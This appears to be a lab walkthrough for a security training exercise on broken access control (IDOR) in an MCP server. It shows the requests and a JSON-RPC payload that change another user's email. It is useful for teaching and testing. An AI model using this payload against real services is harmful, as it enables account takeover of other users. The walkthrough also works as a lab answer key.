\# MCP Broken Access Control



\### Lab: Change another user's email through MCP.



1\. \*\*Get API key:\*\* Log in and copy your API key from the My account page.



2\. \*\*Initialize MCP:\*\* Send `POST /mcp` with:

&#x20;  - `Content-Type: application/json`

&#x20;  - `Accept: application/json, text/event-stream`

&#x20;  - `Authorization: Bearer YOUR-API-KEY`



3\. \*\*List tools:\*\* Send `tools/list`. Notice `update\_email` accepts both `email` and `username`.



4\. \*\*Verify identity:\*\* Call `get\_account\_details`. Confirm that you are authenticated as `wiener`.



5\. \*\*Exploit IDOR:\*\* Call `update\_email` with `carlos` as the username:

&#x20;  ```json

&#x20;  {"jsonrpc":"2.0","id":4,"method":"tools/call","params":{"name":"update\_email","arguments":{"email":"attacker@exploit.net","username":"carlos"}}}

&#x20;  ```



6\. \*\*Solve the lab:\*\* The server changes Carlos's email instead of restricting the operation to your own account.



\*\*Vulnerability:\*\* Broken Access Control (IDOR).



\*\*Root cause:\*\* The server trusts the user-supplied `username` without verifying ownership.

